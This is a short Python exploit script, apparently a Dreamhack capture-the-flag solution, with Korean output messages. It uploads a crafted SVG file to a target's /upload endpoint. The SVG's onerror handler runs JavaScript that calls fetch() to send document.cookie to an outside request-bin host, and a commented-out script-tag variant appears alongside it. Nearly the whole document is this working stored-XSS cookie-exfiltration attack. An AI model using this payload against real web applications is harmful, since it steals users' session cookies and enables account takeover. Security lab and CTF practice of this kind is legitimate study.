import requests

TARGET = "http://localhost:8080"
BIN = "https://hrmzvpi.request.dreamhack.games"

js = f"fetch('{BIN}/?c=' + encodeURIComponent(document.cookie))"   

# svg = (
#     '<svg xmlns="http://www.w3.org/2000/svg">' + '<script>' + js + '</script>' + '</svg>'
# )

svg = (
    '<svg xmlns="http://www.w3.org/2000/svg">'
        '<image href="???" onerror="' + js + '"/>'
    '</svg>'
)

print("[+] SVG:", svg)

files ={"file": ("x.svg", svg, "image/svg+xml")}
res = requests.post(TARGET + "/upload", files=files)

print("[+] 상태:", res.status_code)
print("[+] 이동한 주소:", res.url)
print("[+] 이제 Request Bin을 새로고침해서 c= 값의 DH{ 를 찾으세요")